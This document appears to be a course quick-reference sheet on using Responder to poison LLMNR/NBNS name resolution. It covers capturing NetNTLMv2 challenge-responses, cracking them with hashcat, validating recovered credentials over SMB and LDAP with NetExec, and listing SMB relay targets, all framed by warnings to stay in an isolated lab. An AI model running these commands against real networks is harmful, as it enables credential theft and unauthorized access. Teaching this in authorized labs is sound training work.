---
id: CHEAT-11
title: Responder, NTLM and Name Resolution
type: shared-quick-reference
status: validated
version: "1.0.0"
owner: TCOD
audience: [student]
export: include
last_reviewed: 2026-08-19
tags: []
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-08-19
---

# Responder, NTLM and Name Resolution

> [!danger]
> Run Responder only on an isolated, explicitly authorized interface. Never capture organizational or public-network authentication traffic.

## Name-Resolution Context

Common fallback mechanisms:

```text
DNS   preferred name resolution
LLMNR link-local multicast name resolution
NBNS  NetBIOS Name Service
mDNS  multicast DNS
```

A failed DNS lookup can cause a client to try one or more local fallback mechanisms, depending on OS and policy.

## Interface Selection

```bash
ip -brief address
ip route
```

Confirm the exact isolated lab interface before starting.

## Start Responder

```bash
sudo responder -I <LAB_INTERFACE> -dwv
```

Review installed options:

```bash
responder --help
```

Stop with `Ctrl+C` when the exercise is complete.

## Capture Storage

Responder typically stores logs under its installation log directory. Copy only the intended challenge-response entry into a dedicated evidence file:

```bash
mkdir -p hashes/responder
```

Do not mix unrelated captured identities into the cracking file.

## NetNTLMv2 Format and Cracking

Typical Hashcat mode:

```bash
hashcat -m 5600 netntlmv2.txt <WORDLIST>
```

Show:

```bash
hashcat -m 5600 netntlmv2.txt <WORDLIST> --show
```

## Important Distinction

```text
NetNTLMv2 challenge-response is not the NTLM hash stored in SAM/NTDS.
It is normally cracked offline.
It cannot automatically be used wherever pass-the-hash is accepted.
```

## Validate Recovered Credentials

Test deliberately across relevant protocols and hosts:

```bash
nxc smb <TARGETS> \
  -d <DOMAIN> \
  -u '<USER>' \
  -p '<PASSWORD>'
```

```bash
nxc ldap <DC> \
  -d <DOMAIN_FQDN> \
  -u '<USER>' \
  -p '<PASSWORD>'
```

Record valid authentication separately from administrative access.

## Observe Name Resolution

Wireshark display filters:

```text
llmnr
nbns
mdns
dns
ntlmssp
```

Tcpdump:

```bash
sudo tcpdump -i <LAB_INTERFACE> -nn \
  'udp port 53 or udp port 5355 or udp port 137 or udp port 5353'
```

## Safe Lab Workflow

```text
1. Confirm isolated interface.
2. Confirm intended unresolved hostname.
3. Start packet capture.
4. Start Responder.
5. Trigger the authorized client behavior.
6. Capture one intended identity.
7. Stop Responder.
8. Preserve minimal evidence.
9. Crack offline if required.
10. Delete captured material during reset.
```

## Relay Considerations

NTLM relay is a different technique from offline cracking and depends on protocol behavior, signing requirements, endpoint configuration, and the user's explicit authorization. Do not infer relay viability merely because a challenge-response was captured.

Check SMB signing with authorized tools:

```bash
nxc smb <TARGETS> --gen-relay-list relay-targets.txt
```

Verify exact syntax in the installed NetExec version.

## Common Problems

```text
No capture → wrong interface, no trigger, DNS resolves successfully, fallback disabled
Wrong identity → unrelated host/user generated traffic
Hashcat rejects line → malformed/truncated capture
Credential cracks but fails → wrong domain/context, password changed, capture from machine account
Responder disrupts services → enabled poisoning/server modules conflict with intended lab service
```

## Cleanup

- Stop Responder.
- Remove captured challenge-response files from student images.
- Remove cracked-password output.
- Restore any intentionally unresolved-name trigger to its clean state.
- Retain only sanitized evidence where required.
